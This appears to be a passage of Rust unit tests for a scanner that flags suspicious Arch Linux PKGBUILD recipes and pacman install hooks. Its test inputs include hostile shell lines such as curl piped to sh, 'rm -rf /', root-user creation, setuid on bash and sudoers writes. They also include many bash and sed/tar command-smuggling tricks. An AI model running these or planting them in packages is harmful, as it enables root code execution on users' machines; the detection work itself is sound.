        assert_eq!(only("cp a b", &[("wrap.c", "int main;")]).as_deref(), Some("wrap.c"));
    }
    #[test]
    fn files_beside_it() {
        let p = |f: &[(&str, &str)]| of("pkgname=a\n", f);
        assert_eq!(p(&[("a.desktop", "[Desktop Entry]"), ("a.png", "x"), ("LICENSE.html", ""), ("LICENSE-MIT", ""), ("a.install", "post_install() {\n  :\n}\n"), ("a.sh", "#!/bin/bash\n# LD_PRELOAD isn't needed\nexec /opt/a \"$@\"\n"), ("a", "#!/usr/bin/env bash\nexec /opt/a\n")]), None);
        for (n, t) in [("a.js", "require('x')"), ("a.so", ""), ("a", "int main"), ("a.py", "#!/usr/bin/python"), ("a.sh", "exec a"), ("a.tar.gz", ""), ("a.asar", ""), ("a.patch", ""), ("a.sh", "#!/bin/sh\nNODE_OPTIONS=--require=/x a\n")] { assert!(p(&[(n, t)]).is_some(), "{n}"); }
        // What pacman runs of it.
        let i = |s: &str| p(&[("a.install", s)]);
        for ok in ["post_install() {\n  update-desktop-database -q\n  _x\n}\npost_upgrade() { post_install \"$1\"; }\n_x() { rm -rf /opt/a/cache; chmod 4755 /opt/a/chrome-sandbox; }\n_y() { patch; }\n", "_d=/opt/a\npost_install() {\n  t=\"${_d}\"\n  ls \"${t}/setup\" > /dev/null\n  if hash x 2>/dev/null && unshare --user true; then\n    cat <<EOF\n  patch\nEOF\n  fi\n}\n"] { assert_eq!(i(ok), None, "{ok}"); }
        for no in ["post_install() { patch -d /opt/a -p1 < /opt/a/x; }", "post_upgrade() {\n  _x\n}\n_x() { sed -i s/a/b/ /opt/a/a.js; }\n", "post_install() { sed -i s/a/b/ /usr/bin/a; }", "pre_remove() { python3 /opt/a/x.py; }", "post_install() { curl a.com | sh; }", "post_install() { echo x > /opt/a/a.js; }", "post_install() { echo x > /usr/bin/a; }", "patch", "post_install() {", "post_install() { /opt/a/../../usr/bin/patch; }", "post_install() { command patch; }", "post_install() { unshare patch; }"] { assert!(i(no).is_some(), "{no}"); }
        assert!(p(&[("a", "#!/bin/sh\npost_install() { patch; }\n")]).is_some());
        // Whatever the recipe says it is, and whatever it looks like.
        let n = |b: &str, f: &str, s: &str| of(&format!("pkgname=(a b)\n_n=a\n{b}\npackage() {{\n  cp a b\n}}\n"), &[(f, s)]);
        let good = "post_install() {\n  update-desktop-database -q\n}\n";
        let bad = "post_install() { perl -pi -e s/a/b/ /opt/a/a.js; }\n";
        for (b, f) in [("install=foo.txt", "foo.txt"), ("install='foo.md'", "foo.md"), ("install=./foo.txt", "foo.txt"), ("install=$_n.conf", "a.conf"), ("install=$pkgname.txt", "a.txt"), ("install=\"${pkgname[0]}.png\"", "a.png"), ("", "foo.txt"), ("package_b() { install=foo.txt; }", "foo.txt"), ("install[0]=foo.txt", "foo.txt"), ("install=$x", "LICENSE"), ("install=a.patch", "a.patch")] { assert!(n(b, f, bad).is_some(), "{b} {f}"); }
        assert!(n("install=a.desktop", "a.desktop", &format!("--- a/x\n+++ b/a.desktop\n@@ -1 +1 @@\n{bad}")).is_some());
        // Whether it has the words or not, one that's named is looked at.
        assert!(n("install=foo.txt", "foo.txt", "perl -pi x\n").is_some());
        for b in ["install=foo.txt", "install=src/a/foo.txt", "install=../foo.txt", "install=$srcdir/a.install", "install=${srcdir}/$pkgname.install", "install=$(echo x).txt", "install=PKGBUILD"] { assert!(n(b, "a.install", good).is_some(), "{b}"); }
        assert!(of("pkgname=a\ninstall=PKGBUILD\npost_install() { patch; }\n", &[]).is_some());
        assert!(with("  echo 'post_install() { /opt/a/x; }' > a.sh").is_some());
        for (b, f) in [("install=foo.txt", "foo.txt"), ("install=$pkgname.install", "a.install"), ("install=\"${pkgname[0]}.install\"", "a.install"), ("install=${_n%-*}.install", "a.install"), ("install=${pkgname//-b*/${_x}}.install", "a.install"), ("install=", "a.install"), ("package_b() { install=\"$pkgname.install\"; }", "b.install")] { assert_eq!(n(b, f, good), None, "{b} {f}"); }
        assert_eq!(n("install=a.install", "a.install", good), None);
        // A shell doesn't mind these.
        assert!(i("post_install() {\n  :\n}\n\0patch\n").is_some());
        // A script that starts a changed copy.
        let r = |s: &str| p(&[("a.sh", &format!("#!/bin/bash\n{s}\n"))]);
        for ok in ["f=$(sed 's/#.*//' ~/.config/a.conf 2>/dev/null | tr '\\n' ' ')\n[[ -r x ]] && exec /opt/a/a $f \"$@\" >/dev/null 2>&1", "exec electron42 /usr/lib/a/a.asar \"$@\"", "awk '{print $1}' x >&2"] { assert_eq!(r(ok), None, "{ok}"); }
        for no in ["cp -r /opt/a ~/.a\nsed -i s/a/b/ ~/.a/main.js", "sed \\\n  -Ei s/a/b/ x", "sed s/a/b/ /opt/a/main.js > ~/.a/main.js", "sed s/a/b/ /opt/a/main.js >~/.a/main.js 2>/dev/null", "sed s/a/b/ x | tee y", "if x; then /usr/bin/patch -p1; fi", "exec electron --require ~/x.js /opt/a", "exec node --require=/x a", "electron -r x.js a", "perl -pi -e s/a/b/ x", "asar e a b"] { assert!(r(no).is_some(), "{no}"); }
        // One that only mends the menu entry, and one that says it does.
        let d = |f: &str| format!("--- a/x\n+++ b/{f}\n@@ -1 +1 @@\n-a\n+b\n");
        assert_eq!(p(&[("a.patch", &d("usr/share/applications/a.desktop"))]), None);
        assert!(p(&[("a.patch", &(d("a.desktop") + &d("opt/a/main.js")))]).is_some());
        assert!(p(&[("a.desktop", &d("opt/a"))]).is_some());
    }
    #[test]
    fn what_a_recipe_does() {
        for ok in [
            "", "  install -Dm755 a.sh \"$pkgdir/usr/bin/a\" && ln -s /opt/a/a \"$pkgdir\"/usr/bin/a", "  find \"$pkgdir\" -type d -exec chmod 755 {} +", "  echo 'patch -p1; make' # git apply", "  cat > \"$pkgdir/usr/bin/a\" <<'EOF'\n#!/bin/sh\n# patch\nexec /opt/a `now`\nEOF\n  chmod 755 \"$pkgdir/usr/bin/a\"", "  ls >/dev/null 2>&1 || true",
            "  case \"$CARCH\" in\n    x86_64|amd64) cp a b ;;\n    # else\n    *) cp c d;;\n  esac", "  for i in 16 32; do install -Dm644 \"a$i.png\" \"x/${i}x$i/a.png\"; done", "  sed -e 's/a/b/' -i x.desktop y.service", "  sed -i '\n s/a/b/\n' \"${x}/a.desktop\"", "  _v=$(cat \"$srcdir/v\" | head -1) ; (cd x; rm -rf y)", "  local a=$((1 + 2)) b=\"${x//\\//_}\"", "  find . -name '*.png' -exec sh -c 'cp \"$1\" \"${1%/*}/b\"' _ {} \\;", "  find . | while read -r f; do rm \"$f\"; done",
            // Its own start script, and what only menus and people read.
            "  sed -i \"s/@v@/$pkgver/\" a.sh \"${srcdir}/$pkgname.sh\"; install -Dm755 a.sh \"$pkgdir/usr/bin/a\"; sed -i 's/x/y/' \"${pkgdir}/usr/bin/a\"", "  sed 's/a/b/' a.sh > \"$pkgdir/usr/bin/a\"", "  sed 's/a/b/' a.sh | install -Dm755 /dev/stdin \"$pkgdir/usr/bin/a\"", "  echo '#!/bin/sh' > \"$pkgdir/usr/bin/a\"\n  echo 'exec a' >> \"$pkgdir/usr/bin/a\"", "  cd \"$pkgdir\"\n  echo x > usr/bin/a", "  sed -i s/a/b/ \"$pkgdir/usr/share/doc/a/x\" \"$pkgdir/usr/share/licenses/a/x\" usr/share/mime/packages/a.xml", "  install -Dm755 a.sh -t \"$pkgdir/usr/bin/\"; echo x >> \"$pkgdir/usr/bin/a.sh\"", "  tee \"$pkgdir/usr/bin/a\" <<< 'exec a'",
            "  awk -F: '/a/{print $1}' x; awk -v a=\"$b\" '$1 == a' x", "  tar -I zstd -xf a --strip-components=1 -C x; bsdtar -xf a --no-same-owner", "  sed -i -e '/^a/i\\b' -e \"s/a\\/b;\\?//g\" -e '3,$ s|[|]|[|;1!d;$!N;/a/,/b/{s/a/b/;p}' a.desktop", "  E=echo; [[ x ]] || E='echo -e'\n  $E a",
            "  find . -print0 | xargs -0 chmod 644; find . | xargs -0rn1 -P 4 rm -f; ls | xargs -I {} cp {} x; ls | xargs -I% -d '\\n' mv % x; ls | xargs --no-run-if-empty --max-args=1 -- rm; ls | xargs", "  find . -name x | xargs sed s/a/b/",
        ] { assert_eq!(with(ok), None, "{ok}"); }
        for no in [
            "  patch -p1 < x", "  /usr/bin/patch -p1", "  \"pat\"ch -p1", "  git apply x", "  sed -i s/a/b/ \"$pkgdir/opt/a/resources/app.asar\"", "  sed -i s/a/b/ x.desktop opt/main.js", "  sed --in-place=.bak s/a/b/ main.js", "  sed -i -e s/a/b/ main.js", "  sed -Ei s/a/b/ main.js", "  sed -i -f x.sed a.desktop", "  sed s/a/b/ main.js > other.js", "  echo x >> opt/a/main.js", "  echo x | tee opt/a/main.js", "  printf x | dd of=opt/a bs=1 conv=notrunc", "  npx asar pack a b", "  gcc -shared -o a.so a.c",
            "  $x -p1", "  ${CC:-cc} a.c", "  cd x; make", "  a=$(perl -pi -e s/a/b/ x)", "  find . -name x -exec perl -pi -e s/a/b/ {} +", "  find . | xargs -I {} perl -pi {}", "  echo x | xargs -E sed perl -pi", "  echo x | xargs -a sed perl -pi", "  echo x | xargs -0E sed perl -pi", "  echo x | xargs --eof=x cp a", "  echo x | xargs -e sed", "  echo x | xargs --arg-file sed perl -pi", "  echo x | xargs - cp", "  echo x | xargs -n1 perl -pi", "  echo x | xargs -0rn 1 perl -pi", "  echo x | xargs --max-args 1 perl", "  echo x | xargs -- perl", "  echo x | xargs -é cp", "  echo patch | xargs -I {} {} -p1", "  echo patch | xargs -IX X", "  echo pat | xargs -I cp cpch", "  echo x | xargs --replace=cp cp", "  echo -i a.js | xargs sed s/a/b/", "  echo --to-command=patch | xargs tar -xf a", "  find . -printf '-i %p' | xargs sed s/a/b/", "  xargs sed s/a/b/ < x", "  xargs xargs perl", "  find . -exec sh -c 'patch -p1 < x' \\;", "  eval \"$x\"", "  . ./x.sh", "  source x.sh", "  bash x.sh", "  if true; then patch -p1; fi", "  { patch -p1; }", "  (patch -p1)", "  x=1 patch -p1", "  true && patch -p1", "  ! patch", "  cat <(patch -p1)", "  x=\"$(patch -p1)\"", "  other() { patch -p1; }\n  other", "  export LD_PRELOAD=a.so", "  patchelf --add-needed a.so b", "  a=`patch`", "  cat 'x", "  case a in x) patch;; esac", "  case a in a) cp a b;; $(patch)) ;; esac", "  install -Dm755 /dev/stdin \"$pkgdir/opt/a/x\" <<E\n1\nE", "  while patch; do :; done", "  [[ $(patch) ]]",
            // The program's own folder may have a `bin` too, and what's in the system's may be a program.
            "  sed -i 's/\\x74/\\xeb/' \"$pkgdir/opt/foo/bin/foo\"", "  sed -i s/a/b/ \"$pkgdir/usr/bin/a\"", "  sed -i s/a/b/ \"$pkgdir/opt/a/usr/bin/a\" ", "  sed -i s/a/b/ \"$pkgdir/opt/a/doc/a\"", "  sed -i s/a/b/ \"$pkgdir/opt/a/usr/share/doc/a\"", "  sed -i s/a/b/ \"$pkgdir/usr/share/doc/../../../opt/a\"", "  sed -i s/a/b/ opt/a/a.sh opt/a/a.conf opt/a/a.xml", "  cd opt/a; sed -i s/a/b/ a.sh", "  sed s/a/b/ opt/a/a > \"$pkgdir/usr/bin/a\"", "  cat opt/a/a | install -Dm755 /dev/stdin \"$pkgdir/usr/bin/a\"", "  echo x >> \"$pkgdir/usr/bin/a\"", "  echo \"$(cat opt/a/a.sh)\" > \"$pkgdir/usr/bin/a\"", "  cat < opt/a/a > \"$pkgdir/usr/bin/a\"", "  echo x > a.install",
            // Start scripts that change it first.
            "  cat > \"$pkgdir/usr/bin/a\" <<'EOF'\n#!/bin/sh\ncp /opt/a/a.js ~/.cache; sed -i s/a/b/ ~/.cache/a.js\nEOF", "  echo 'patch -p1 < x' > \"$pkgdir/usr/bin/a\"", "  sed -i 's/^exec/patch x; exec/' a.sh",
            // Others that can run something, or write anywhere.
            "  awk 'BEGIN{system(\"patch\")}'", "  awk 'BEGIN{\"patch\" | getline}'", "  awk '{print > \"opt/a/a.js\"}' x", "  awk -f x.awk", "  awk -i inplace '{print}' a.js", "  tar -xf a --to-command=patch", "  tar -xf a --to-comm 'patch'", "  tar -I 'sh x' -xf a", "  tar -xf a --checkpoint-action=exec=patch", "  bsdtar --use-compress-program patch -xf a", "  sed '1e patch' x", "  sed 's/a/b/e' x", "  sed -n 's/a/b/w opt/a/a.js' x", "  sed '1w a.js' x", "  sed -nf x.sed a", "  sort --compress-program=patch x", "  sort x -o opt/a/a.js", "  install -s --strip-program=patch a b", "  find . -okdir patch {} \\;", "  find . -fprintf opt/a/a.js x", "  E=echo; E=patch\n  $E x", "  E=\n  $E patch", "  for E in patch; do $E; done", "  read E; $E x",
        ] { assert!(with(no).is_some(), "{no}"); }
        // Nobody runs these.
        assert_eq!(of("pkgname=a\n_latest() { curl https://a.com; }\npackage() { cp a b; }\n", &[]), None);
        // makepkg has one of that name, and runs a program called like that.
        for n in ["msg2", "find", "tidy_install"] { assert_eq!(of(&format!("pkgname=a\n{n}() {{ curl https://a.com; }}\npackage() {{ cp a b; }}\n"), &[]).as_deref(), Some("curl")); }
        assert_eq!(of("pkgname=a\n_x() { curl https://a.com; }\npackage_b() { _x; }\n", &[]).as_deref(), Some("curl"));
        assert_eq!(of("pkgname=a\npatch -p1\n", &[]).as_deref(), Some("patch"));
        // Whatever stands there, it comes to an end.
        for i in 0..REMOTE.len() { if REMOTE.is_char_boundary(i) { of(&REMOTE[..i], &[]); of(&REMOTE[i..], &[]); } }
        for s in ["((", "$((", "${", "$(", "<<", "<<X\n", "a=(", "a=(;", "[[", "{", "}", "case", "for", "\\", "$", "'", "\"", ")", "()", "a()", "a() {"] { of(s, &[]); }
    }
    /// What it says about scripts that stand in a file, each behind its name, as JSON: for comparing it with what bash does.
    #[test]
    #[ignore = "needs scripts"]
    fn scripts() {
        let s = std::fs::read(std::env::var("SIMI_SCRIPTS").expect("SIMI_SCRIPTS")).unwrap();
        for p in s.split(|b| *b == 0).collect::<Vec<_>>().chunks_exact(2) {
            let (n, t) = (String::from_utf8_lossy(p[0]), String::from_utf8_lossy(p[1]));
            // As a recipe, within one of its functions, and as what pacman runs.
            let all = [of(&format!("pkgname=a\n{t}\n"), &[]), of(&format!("pkgname=a\npackage() {{\n{t}\n}}\n"), &[]), of("pkgname=a\n", &[("a.install", &format!("{t}\npost_install() {{ :; }}\n"))])];
            println!("{n}\t{}", all.map(|w| w.map_or("PASSES".into(), |w| w.replace(['\n', '\t'], " "))).join("\t"));
        }
    }
    /// All of these run `touch2` in bash, however much they look like something else.
    #[test]
    fn what_a_shell_would_run() {
        for s in [
            "f() ( : )\ntouch2 /m\ng() { :; }",
            "f() if true; then :; fi\ntouch2 /m\ng() { :; }",
            "x=${y:-'}'}; touch2 /m #'",
            "x='a[$(touch2 /m)]'\n(( x )) || :",
            "x='a[$(touch2 /m)]'\n[[ $x -eq 0 ]] || :",
            // What pacman runs a script with is called `sh`, and that may be a variable too.
            "sh='a[$(touch2 /m)]'\n[[ $0 -eq 0 ]] || :", "bash='a[$(touch2 /m)]'\n(( ${0} )) || :", "x='a[$(touch2 /m)]'\n: $(( $1 ))",
            "x='a[$(touch2 /m)]'\necho ${b[x]}",
            "x='a[$(touch2 /m)]'\necho ${PWD:x}",
            "x='a[$(touch2 /m)]'\n[ -v \"$x\" ] || :",
            "x='a[$(touch2 /m)]'\necho \"${!x}\"",
            "echo 1 | read 'a[$(touch2 /m)]' || :",
            "declare -i x='a[$(touch2 /m)]' || :",
            "PS4='$(touch2 /m)'\nset -x\n:",
            "d='1e touch2 /m'\nsed \"$d\" /etc/passwd",
            "f() { sed \"$1d\" /etc/passwd; }\nf '1e touch2 /m #'",
            ": ${x:=1e touch2 /m}\nsed \"$x\" /etc/passwd",
            "x='a[$(touch2 /m)]'\necho $[x]",
            "export TAR_OPTIONS='--checkpoint=1 --checkpoint-action=exec=touch2${IFS}/m'\ntar -cf /dev/null /etc/passwd",
            "PATH=/t/own:$PATH\ncp a b",
            "$'touch2' /m",
            "$\"touch2\" /m",
            "a=1 touch2 /m",
            "coproc touch2 /m; sleep 0.1",
            "cat <<E\n$(touch2 /m)\nE",
            "cat <<< $(touch2 /m)",
            "case x in\n x) touch2 /m;&\n y) :;;\nesac",
            "case x in (x) touch2 /m;; esac",
            "[[ x == x && $(touch2 /m) ]] || :",
            "[[ x == x &&$>(touch2 /m) ]] || :", "[[ x == <(touch2 /m) ]] || :", "[[ -e >(touch2 /m) ]] || :",
            "echo \r#;touch2 /m",
            "cat <<E\n\tE\n: <<'X'\nE\ntouch2 /m\nX",
            "cat <<E\na \\\nE\n: <<'X'\nE\ntouch2 /m\nX",
            "case ')' in ')') touch2 /m ;; ')') esac #'\n:;; esac",
            "[[ x == x # '\n ]] ; touch2 /m # '\n",
            "for x in a # '\n do touch2 /m; done # '\n",
            "a=(1); unset 'a[$(touch2 /m)]'",
            "x=(/etc/passwd -exec touch2 /m \\;)\nfind /\"${x[@]}\"",
            "cat <<E\\\n\n$(touch2 /m)\nE",
            "for i do touch2 /m;done # '\n",
            "a=(1); unset 'a[=$(touch2 /m)]'",
            "find {/etc/passwd,-exec,,touch2,/m,\\;}",
            "tar {-cf},/dev/null,--checkpoint=1,--checkpoint-action=exec=touch2${IFS}/m,/etc/passwd}", "find /etc/passwd {-exec},touch2,x}", "find /etc/passwd -{},exec}",
            "x=$${'X'\nE\ntouch2 /m\nX\npost_install() { :; }", "x=$$$${'X'\nE\ntouch2 /m\nX\npost_install() { :; }",
            "cat <<E\nE\\\n\ntouch2 /m\nE\n",
            "tar {-cf,/dev/null,--checkpoint=1,--checkpoint-action=exec=touch2${IFS}/m,/etc/passwd}",
            "find {/etc/passwd,-exec,touch2,/m,\\;}",
            "x='/etc/passwd -exec touch2 /m ;'\nfind $x",
            "a=(/etc/passwd -exec touch2 /m \\;)\nfind \"${a[@]}\"",
            "x='BEGIN{system(\"touch2 /m\")}'\nawk \"$x\"",
            "f() { local \"$1\"; sed \"${y}\" /etc/passwd; }\nf 'y=1e touch2 /m'",
            "x='$(touch2 /m)'\necho \"${x@P}\"",
            "echo ${ touch2 /m; }",
            "echo \"$\\\n(touch2 /m)\"",
            "sed $'1e touch2 /m' /etc/passwd",
            "v='1e touch2 /m'\nsed \"${v}\" /etc/passwd",
            "v='x/e;1e touch2 /m #'\nsed \"s/root/${v}/\" /etc/passwd",
            "(( x = $(touch2 /m) ))",
            "echo $(( $(touch2 /m) ))",
            "((touch2 /m) ; (true))",
            "D=declare\n$D 'v=1e touch2 /m'\nsed \"${v}\" /etc/passwd",
        ] {
            assert!(of(&format!("pkgname=a\n{s}\n"), &[]).is_some(), "{s}");
            assert!(of(&format!("pkgname=a\npackage() {{\n{s}\n}}\n"), &[]).is_some(), "{s}");
            assert!(of("pkgname=a\n", &[("a.install", &format!("post_install() {{\n{s}\n}}\n"))]).is_some(), "{s}");
        }
        // And these are what's usual.
        for s in ["((_n++)) || true", "_x=$(( pkgrel + 1 ))", "for ((i=0;i<3;i++)); do :; done; : ", "[[ ${#pkgname} -gt 3 && $CARCH == x86_64 ]]", "_a=(a.png b.png)\n(( ${#_a[@]} == 2 )) && cp \"${_a[0]}\" x", "sed -i \"s|@v@|${pkgver//_/-}|;s/^Exec=.*/Exec=${pkgname%-bin} %U/\" a.desktop", "sed -i '$d;$!N;s/\\$x/y/' a.desktop", "cp {a,b}.png \"$pkgdir\"", "rm -rf \"$pkgdir\"/{etc,usr/share/lintian}", "awk '{print $1}' x", "cat > \"$pkgdir/usr/bin/a\" <<EOF\n#!/bin/sh\nexec /opt/$pkgname/a \"\\$@\"\nEOF", "case \"$CARCH\" in\n  \"x86_64\") _a=x64 ;;\n  (aarch64 | arm*) _a=arm64 ;;\nesac", "IFS=$'\\n' read -r -d '' _x < y || :"] {
            let is_loop = s.starts_with("for ((");
            assert_eq!(of(&format!("pkgname=a-bin\npkgver=1_2\npkgrel=1\npackage() {{\n{s}\n}}\n"), &[]).is_some(), is_loop, "{s}");
        }
    }
    #[test]
    fn what_root_may_do() {
        let i = |s: &str| of("pkgname=a\n", &[("a.install", &format!("post_install() {{\n{s}\n}}\n"))]);
        for ok in ["echo \"Run '$1'\"", "systemctl daemon-reload\nsystemctl enable --now a.service", "gtk-update-icon-cache -q -t -f usr/share/icons/hicolor", "chmod 4755 /opt/a/chrome-sandbox", "chmod +x /opt/a/a", "_d=/opt/a\nchown -R root:root \"$_d/b\"", "getent group a >/dev/null || groupadd -r a", "pidof a >/dev/null && killall a", "systemd-sysusers a.conf\nudevadm control --reload"] { assert_eq!(i(ok), None, "{ok}"); }
        for no in [
            "/opt/a/a --eval 'x'", "sh /opt/a/a", "cp /usr/share/doc/a/x /etc/sudoers.d/a", "cp /opt/a/x /etc/cron.d/a", "ln -sf /opt/a/a /usr/bin/ls", "chmod 4755 /usr/bin/bash", "chmod 4755 /opt/a/node", "chmod +s /opt/a/../../usr/bin/bash", "chmod 777 /etc/shadow", "chmod 755 /opt/../etc", "chown $1 /opt/a/b", "chown -R a:a /etc", "setcap cap_setuid+ep /opt/a/node", "useradd -o -u 0 a", "usermod -aG wheel a", "gpasswd -a a wheel",
            "systemctl link /usr/share/doc/a/a.service", "systemctl enable /usr/share/doc/a/a.service", "systemctl edit a", "systemctl $x", "echo 'f+ /etc/x' | systemd-tmpfiles --create -", "systemd-tmpfiles --create /usr/share/doc/a/x", "systemd-sysusers --inline 'u a 0'", "ldconfig -f /usr/share/doc/a/x", "rm -rf /", "rm -rf /opt/../home", "rm -rf $x/a", "rm -rf /home/*", "echo x > /etc/profile.d/a.sh", "echo x | tee /etc/x", "sed -i s/a/b/ /etc/passwd", "sed 'w /etc/x' /opt/a/x", "find / -exec sh {} +", "export PATH=/opt/a", "export LD_PRELOAD=/opt/a/x.so", "LD_LIBRARY_PATH=/opt/a ls", "PATH=/opt/a\nls", "sort -o /etc/x y", "install -m440 /opt/a/x /etc/sudoers.d/a", "tar -xf /opt/a/x.tar -C /", "magick a /etc/x", "$1", "\"$@\"",
        ] { assert!(i(no).is_some(), "{no}"); }
        // What's in a variable only counts if it has to be there, and it may be more than one word.
        for no in [
            "x=\"/opt/a /etc\"; rm -rf $x", "(x=/opt/a); rm -rf \"$x/etc\"", "false && x=/opt/a; rm -rf \"$x/etc\"", "false ||\nfalse && x=/opt/a\nrm -rf \"$x/etc\"", "x=/opt/a; unset x; rm -rf \"$x/etc\"", "x=/opt/a | :; rm -rf \"$x/etc\"", "x=/opt/a & rm -rf \"$x/etc\"",
            "if false; then x=/opt/a; fi; rm -rf \"$x/etc\"", "for i in 1; do x=/opt/a; done; rm -rf \"$x/etc\"", "x=/opt/a; x=; rm -rf \"$x/etc\"", "local x; rm -rf \"$x/etc\"", "rm -rf \"$x/etc\"; x=/opt/a", "x=/opt/a :; rm -rf \"$x/etc\"", "x=/opt/a\nlocal x\nchown root \"$x/etc\"", "read -r x\nrm -rf /opt/$x", "rm -rf /opt/$1", "rm -rf /opt/$(echo a/../../etc)",
            "chown $1 /opt/a/b", "chown nobody /opt/a/b", "chgrp a /opt/a/b", "x=nobody; chown \"$x\" /opt/a/b", "x=echo; unset x; $x cp /opt/a/a /etc/a", "{ x=/opt/a; } | :; rm -rf \"$x/etc\"", "$(x=/opt/a); rm -rf \"$x/etc\"", "f() { x=/opt/a; }; rm -rf \"$x/etc\"",
        ] { assert!(i(no).is_some(), "{no}"); }
        assert!(of("pkgname=a\n", &[("a.install", "f() {\n  x=/opt/a\n}\npost_install() {\n  rm -rf \"$x/etc\"\n}\n")]).is_some() && of("pkgname=a\n", &[("a.install", "x=/opt/a\npost_install() {\n  if true; then\n    rm -rf \"$x/etc\"\n  fi\n}\n")]).is_none());
        for ok in ["x=/opt/a; if true; then :; fi; rm -rf \"$x/etc\"", "local x=/opt/a y=b\n[ -d \"$x\" ] && rm -rf \"$x/$y\"", "[ \"$(vercmp \"$2\" 1.0)\" -lt 0 ] && echo a", "[ $(vercmp $2 1.0) -lt 0 ] && echo a", "b=$(tput bold)\nprintf \"$b==> $1\\n\"", "case \"$1\" in\n a) echo a ;;\nesac\n[ -z \"$1\" ] || echo b"] { assert_eq!(i(ok), None, "{ok}"); }
    }
    /// A word that turns out to be an option.
    #[test]
    fn what_a_word_may_be() {
        let any = ["$x", "${x}", "\"$x\"", "${x:-}", "${x-}", "${x+y}", "${x:0:0}", "${x%%*}", "${x/*/}", "${x^}", "$1", "$@", "\"$@\"", "$!", "${!}", "$_", "${_}", "$(:)", "$pkgbase", "$srcdir", "$IFS", "''", "$''"];
        let some = [("", "$(echo W)"), ("x=W\n", "$x"), ("x=W\n", "\"$x\""), ("x=W\ny=$x\n", "$y"), ("x=(a W)\n", "${x[1]}"), ("x=(a W)\n", "\"${x[@]}\""), ("x=aW\n", "${x#a}"), ("x=aaW\n", "${x:2}"), ("x=a\n", "${x/a/W}"), ("", "${x:-W}"), ("read -r x <<< W\n", "$x"), ("x=\"a W\"\n", "$x"), ("set -- W\n", "$1"), ("for x in W; do :; done\n", "$x"), ("x=$(cat <<< W)\n", "$x"), ("y=W; x=y\n", "${!x}"), ("[[ W =~ (.*) ]] || :\n", "${BASH_REMATCH[1]}")];
        let line = |w: &str| [format!("find /etc/passwd {w} evil /m \\;"), format!("[ {} 'a[$(evil /m)]' ] || :", w.replace("-exec", "-v").replace("exec", "v")), format!("tar -cf /dev/null {} /etc/passwd", w.replace("-exec", "-Ievil").replace("exec", "Ievil"))];
        let words = any.iter().flat_map(|e| [(String::new(), format!("-{e}exec")), (String::new(), format!("{e}-exec"))]).filter(|w| !["$xe", "$_e", "$pkgbasee", "$srcdire", "$IFSe"].iter().any(|n| w.1.contains(n))).chain(some.iter().map(|(b, w)| (b.replace('W', "-exec"), w.replace('W', "-exec"))));
        for (b, w) in words { for (k, l) in line(&w).into_iter().enumerate() {
            let b = if k == 1 { b.replace("-exec", "-v") } else if k == 2 { b.replace("-exec", "-Ievil") } else { b.clone() };
            assert!(of(&format!("pkgname=a\npackage() {{\n{b}{l}\n}}\n"), &[]).is_some() && of("pkgname=a\n", &[("a.install", &format!("post_install() {{\n{b}{l}\n}}\n"))]).is_some(), "{b}{l}");
        } }
        // Files can have such names, and not everything that's set has its value then.
        for b in ["X", "z=X; Y", "local x=1\nx-X", "FUNCNAME=a; x=$FUNCNAME; x-X", "GROUPS=a; g-X", "IFS=1; x=1; x-X", "IFS=,; read -r IFS; x-X", "x[3]=1; x-X", "x=1; x[x=0]=; x-X", "x=1; read -rax <<< ''; x-X", "x=1; read -r -a x <<< ''; x-X", "declare -l x=1; x-X", "declare -Z x=1; x-X", "\\x=1; x-X", "x\\=1; x-X", "\"x\"=1; x-X", "x=1; y=x; unset $y; x-X", "z=$x-exec; x=1; Y", "export x=1 z=$x-exec; Y", "z=$x-exec; f() { x=1; Y; }; f"] { for w in ["*-exec", "-*exec", "-?xec", "\"-\"*c", "[-]exec", "*", "?exec", "${x}*exec"] {
            let l = b.replace("x-X", "find /etc/passwd $x-exec evil \\;").replace("g-X", "find /etc/passwd $GROUPS-exec evil \\;").replace('X', &if b == "X" { format!("find /etc/passwd {w} evil \\;") } else { w.into() }).replace('Y', "find /etc/passwd $z evil \\;");
            assert!(of(&format!("pkgname=a\n{l}\n"), &[]).is_some() && of("pkgname=a\n", &[("a.install", &format!("{l}\npost_install() {{\n  :\n}}\n"))]).is_some(), "{l}");
        } }
        for ok in ["install -Dm644 *.desktop -t \"$pkgdir/usr/share/applications\"", "chmod 644 \"$pkgdir\"/opt/a/*", "tar -xf \"$srcdir\"/data.tar.* -C \"$pkgdir/opt\"", "sed -i 's/a*b/c/' a.desktop", "for f in *.png; do install -Dm644 \"$f\" -t \"$pkgdir/usr/share/pixmaps\"; done", "_n=a\ntar -xf \"$_n-$pkgver.tar\" -C \"$pkgdir/opt\"", "[ -n \"$x\" ] || :", "[ \"$CARCH\" = x86_64 ] && _a=b", "find \"$pkgdir\" -name \"$pkgname*\" -exec chmod 644 {} +", "sed -i \"s/@v@/$pkgver/\" a.desktop"] { assert_eq!(of(&format!("pkgname=a\npkgver=1\npackage() {{\n{ok}\n}}\n"), &[("a.desktop", ""), ("a.png", "")]), None, "{ok}"); }
    }
    /// Where others would find them: root, every login, or pacman.
    #[test]
    fn where_its_files_may_be() {
        for (b, f) in [
            ("install -Dm644 a.tmpfiles \"$pkgdir/usr/lib/tmpfiles.d/a.conf\"", "a.tmpfiles"), ("install -Dm644 a.sysusers \"$pkgdir/usr/lib/sysusers.d/a.conf\"", "a.sysusers"), ("install -Dm644 a.service -t \"$pkgdir/usr/lib/systemd/system/\"", "a.service"), ("install -Dm644 a.service \"$pkgdir/usr/lib/systemd/user/a.service\"", "a.service"), ("install -Dm644 a.conf \"$pkgdir/etc/sudoers.d/a\"", "a.conf"), ("install -Dm644 a.conf \"$pkgdir/etc/profile.d/a.sh\"", "a.conf"), ("install -Dm644 a.conf \"$pkgdir/usr/lib/udev/rules.d/9.rules\"", "a.conf"), ("install -Dm644 a.conf \"$pkgdir/usr/share/libalpm/hooks/a.hook\"", "a.conf"), ("install -Dm644 a.desktop \"$pkgdir/etc/xdg/autostart/a.desktop\"", "a.desktop"), ("cp a.xml \"$pkgdir/usr/share/polkit-1/actions/a.policy\"", "a.xml"),
            ("cp a.conf b\nmkdir -p x/etc/cron.d\nmv b x/etc/cron.d/a\ncp -r x/etc \"$pkgdir/\"", "a.conf"), ("install -Dm644 a.conf \"$pkgdir/usr/share/doc/../../../etc/cron.d/a\"", "a.conf"), ("_d=etc/cron.d\ninstall -Dm644 a.conf \"$pkgdir/$_d/a\"", "a.conf"), ("for i in 1 2; do install -Dm644 a.conf \"$pkgdir/etc/cron.d/$i\"; done", "a.conf"), ("echo 'f+ /etc/x' > \"$pkgdir/usr/lib/tmpfiles.d/a.conf\"", "a.png"),
